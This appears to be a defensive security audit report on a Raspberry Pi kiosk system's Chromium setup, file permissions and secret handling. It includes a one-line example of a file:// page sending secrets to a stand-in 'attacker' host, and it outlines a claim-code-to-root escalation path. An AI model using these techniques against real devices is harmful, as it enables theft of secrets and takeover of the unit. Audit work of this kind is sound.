# 08. Local attack surface: kiosk user, Chromium, files and permissions

Audit date: 2026-12-08, branch claude/kind-cerf-q7d7v7

## Scope

This audit covers the kiosk user and cage+Chromium in tvlink.service. It looks at:

- Chromium flags (eg --no-sandbox, a remote debugging port, disable-web-security, file access).
- What the displayed untrusted web page can reach (the localhost console API, file://).
- splash.html: XSS through the unit name, IP or claim code.
- File and directory permissions created by install.sh (world-writable paths, readable secrets).
- /tmp usage and predictable paths.
- Screenshot handling.
- Log files that contain secrets.

## Summary

| Severity | Count |
|----------|-------|
| High     | 0     |
| Medium   | 1     |
| Low      | 2     |
| Info     | 1     |

Key takeaways:

1. /run/tvlink/status.js holds secrets: the board URL with its key, the console claim code and the hotspot password.
   Any local-content index.html runs at file:// with no iframe sandbox, so it can include that file and send the
   values off the unit. On an unclaimed unit, the claim code leads to root through `tvlink update`.
2. The claim code is world-readable (claim file mode 0644, status.js under umask 022). Any local process can claim
   an unclaimed console and then escalate to root.
3. The documented tunnel-token command passes the token on sudo's command line. Sudo logs it to the journal and
   ps shows it while the command runs.

The Chromium launch itself looks sound: it has no --no-sandbox flag, uses no TCP debugging port and does not weaken
web security. splash.html shows no XSS.

## Findings

| ID    | Severity | Title | Location |
|-------|----------|-------|----------|
| 08-01 | Medium | Local-content index.html at file:// can read status.js secrets and send them off the unit | tvlink:211-226, 239-245; splash.html:108-162; tvlink-content:41,66-68 |
| 08-02 | Low | Documented tunnel-token command puts the token on sudo's command line (logged, visible in ps) | docs/cloudflare.md:35; tvlink-console.sudoers:6; tvlink:897-906 |
| 08-03 | Low | Claim code is readable by every local account, which allows claim then root via `tvlink update` | tvlink-console:691-699; tvlink-console.service:16-17; tvlink:213-214 |
| 08-04 | Info | Screenshots of the live board are world-readable, in RAM and on the card | tvlink-agent:378-381,464-467; tvlink:697-699 |

## 08-01 (Medium): Local-content index.html at file:// can read status.js secrets and send them off the unit

**Location:** tvlink:239-245, tvlink:211-226, splash.html:108,114-115,130,161-162, tvlink-content:41,66-68,
tvlink:322-324

**Evidence:**

- `put_status` (tvlink:211-226) writes these values into /run/tvlink/status.js as JSONP, `tvlink({...})`:
  - the full BOARD_URL (`"url":%s` from `js "$BOARD_URL"`);
  - the claim code from /run/tvlink-console/claim;
  - the hotspot SSID and password.
- Local content can include an `index.html`, from the SD card, from USB (USB_CONTENT=1) or from synced content.
  tvlink-content accepts `name.lower() == "index.html"` (tvlink-content:41,68).
- The splash shows it in an iframe with no sandbox, from `fileUrl(f)` (splash.html:108,114,130,161-162).
- The Chromium policy (install.sh:86-87) blocks only devtools, view-source and chrome URLs. It does not block file:.
- A file:// page can define `window.tvlink` and then load `<script src="file:///run/tvlink/status.js">`.
  This was confirmed with headless Chrome 158: the page received the whole object. It can then send the values out,
  eg `new Image().src = 'https://attacker/?' + ...`.
- The agent's own comments treat the board link as secret: "never the link: it carries its key"
  (tvlink-agent:412,439).

**Impact:** Some parties can read these values whenever the local content plays (SOURCE=folder, or the board is
down): the CONTENT_URL manifest operator, anyone who compromises that server or its account, and anyone who can
insert a USB stick when USB_CONTENT=1. They get the board URL with its key and the hotspot password. On an
unclaimed unit they also get the claim code. With it they can claim the console, then run
`tvlink update <https tarball> <sha256>` through sudoers, which runs their install.sh as root. The page can also
test whether local files exist through onload/onerror.

**Recommendation:**

- Keep `claim`, `hotspot.password` and the full `url` out of status.js. Have tvlink-agent inject the claim code and
  hotspot details into the splash through CDP in its isolated world, as it already does for the badge. Alternatively,
  keep the secret fields in a file only the agent reads.
- Show local index.html in a sandboxed iframe (`sandbox="allow-scripts"`), or serve it from a separate origin, such
  as a loopback HTTP server.
- Add a managed URLBlocklist entry for `file://*`, with a URLAllowlist for the splash and the content folders.

**Verification:** 2/2 upheld. Default config closes the path (USB_CONTENT=0, blank CONTENT_URL). The documented
content feature opens it to a less-trusted party, so the severity is medium.

## 08-02 (Low): Documented tunnel-token command puts the token on sudo's command line (logged, visible in ps)

**Location:** docs/cloudflare.md:35, tvlink-console.sudoers:6, tvlink-tunnel.service:1-3, tvlink:897-906

**Evidence:**

- docs/cloudflare.md:35 documents `read -rs t && sudo tvlink set TUNNEL_TOKEN="$t"`. This puts the token in the
  argv of both sudo and tvlink.
- On Debian and Raspberry Pi OS, sudo logs allowed commands by default:
  `COMMAND=/usr/local/bin/tvlink set TUNNEL_TOKEN=eyJ...`.
- Only the console account has `!log_allowed`. The console itself uses `set --stdin` because settings "can be
  secrets".
- The first set runs cloudflared_install (apt, about a minute). For that whole time the token is in
  /proc/<pid>/cmdline, which every local account can read.
- tvlink-tunnel.service claims "The token never reaches the command line". docs/operations.md:38 passes Wi-Fi PSKs
  the same way.

**Impact:** The token persists in the journal, which members of adm and systemd-journal can read. During the
install, local users such as kiosk and the service accounts can also read it from ps. With the token, someone can
run a connector for the unit's tunnel and receive console traffic, including login passwords.

**Recommendation:**

- Document the stdin form: `read -rs t && printf 'TUNNEL_TOKEN=%s\n' "$t" | sudo tvlink set --stdin`.
- Have `tvlink set` warn about, or refuse, secret keys (TUNNEL_TOKEN, WIFI?_PSK) passed as arguments.
- Optionally add `Defaults!/usr/local/bin/tvlink !log_allowed`.

**Verification:** 1/1 upheld. The shell expands "$t" into argv, and only the console account suppresses sudo
logging. Exploiting it needs local access, so the severity is low.

## 08-03 (Low): Claim code is readable by every local account, which allows claim then root via `tvlink update`

**Location:** tvlink-console:691-699, tvlink-console.service:16-17, tvlink:213-214, tvlink-console.sudoers:6

**Evidence:**

- `claim_code()` writes /run/tvlink-console/claim with mode `0o600 if FLEET else 0o644`. The directory mode is
  RuntimeDirectoryMode=0755.
- The status loop, running as kiosk, copies the code into /run/tvlink/status.js. That file gets umask 022 and its
  directory is 0755.
- The console listens on `::` port 80. /claim needs only the code plus a CSRF token from the anonymous session that
  the claim form creates.
- Once the unit is claimed, sudoers allows `tvlink update *`, which runs any https tarball's install.sh as root
  (tvlink:817-838).

**Impact:** While the unit is unclaimed, any local process can claim it and then become root. That includes the
kiosk after a Chromium sandbox escape, tvlink-console, and the DynamicUser cloudflared. This bypasses the effort to
keep kiosk away from root (install.sh:28-41: no sudo or adm group, polkit deny, cron.deny). The code is also shown
on screen by design, so the gain is for local software rather than for people.

**Recommendation:**

- Make the claim file 0640 with group kiosk, and its directory 0750.
- Deliver the code to the splash through the agent rather than status.js, or make status.js 0600.
- Consider a short claim window after boot, or refuse claims from loopback.

**Verification:** 1/1 upheld. The modes and the claim-to-update path are confirmed. The issue is limited to the
unclaimed window, and the kiosk must know the code anyway, so the severity is low.

## 08-04 (Info): Screenshots of the live board are world-readable, in RAM and on the card

**Location:** tvlink-agent:378-381,464-467, tvlink:697-699

**Evidence:**

- The agent writes /run/tvlink/screen.jpg and /run/tvlink/last.jpg with the default umask (0644) into
  /run/tvlink (0755).
- lastgood copies last.jpg to /var/lib/tvlink/last.jpg and runs `chmod 644`. /var/lib/tvlink is 0755
  (install.sh:59).

**Impact:** Any local account can see what the board shows, which may be an internal dashboard. The copy on the
card exists only when LAST_GOOD=1, which is not the default. The tvlink-console user reads screen.jpg directly
(tvlink-console:292), so screen.jpg cannot simply be made kiosk-only.

**Recommendation:** Make last.jpg 0640 with group kiosk, in /run and on the card. Make screen.jpg 0640 with a group
shared by kiosk and tvlink-console.

**Verification:** 1/1 upheld. The modes are as stated. The SD-card copy needs a non-default setting and
tvlink-console needs read access, so this is a hardening gap only.

## Rejected during verification

No findings were rejected.

## Coverage

**Read in full:** tvlink.service, install.sh, splash.html, tvlink-agent, tvlink-console.service,
tvlink-console.sudoers, 90-tvlink-usb.rules, tvlink-usb@.service, tvlink-tunnel.service, tvlink-hotspot.service,
tvlink-power.service, tvlink-content.service, tvlink-lastgood.service.

**Read in part:**

- tvlink CLI: conf parsing, check_conf, js(), put_status, content, status_loop, kiosk/browser flags, ir_send/ir,
  net, tunnel, usb, lastgood, ask, screenshot, update, logs, console, set_conf, dispatch.
- tvlink-console: constants, write_file, kiosk_file, read_status, claim_code/claim, sessions, CSRF, client_ip,
  routing, escaping.
- tvlink-content: manifest parsing.
- tvlink-hotspot and tvlink-power: grepped for paths and modes.
- docs: cloudflare.md, operations.md, configuration.md, design.md.

**Tests run:**

- The built-in self-tests of tvlink-agent, tvlink-content, tvlink-hotspot and tvlink-power all pass.
- Headless Chrome 158 confirmed that a file:// page can read a file:// JSONP script.
- A page could not read text inside the agent's closed shadow root through innerText, Selection or window.find.

**Checked and found sound:**

- Chromium flags: no --no-sandbox, no disable-web-security or file-access flags. CDP runs over
  --remote-debugging-pipe with no TCP port. The incognito profile is in /run.
- Policy: devtools, view-source and chrome:// URLs are blocked, and so are file dialogs and downloads.
- The kiosk's home is owned by root. Polkit denies kiosk, and kiosk is in cron.deny.
- splash.html uses textContent throughout. BOARD_URL and the corner value are regex-checked, and file names are
  URI-encoded. There is no XSS through the unit name, IP or claim code.
- Root's handling of kiosk-owned paths is safe: `ask` and `lastgood` run as kiosk, and the code uses O_NOFOLLOW and
  -L checks.
- mktemp use is safe, and root writes secrets under umask 077.
- The USB mount is ro,nosuid,nodev,noexec.
- The tunnel token reaches cloudflared through LoadCredential.
- The board link is kept out of logs.

**Not checked:**

- Real Chromium-on-Pi behaviour, and the cage/logind device ACLs.
- Whether Chromium's stderr in the journal ever contains URLs.
- Chrome's Local Network Access handling when a remote board page calls http://127.0.0.1.
- DNS rebinding against the console's missing Host check (out of scope). No state-changing request was found that
  works without credentials.
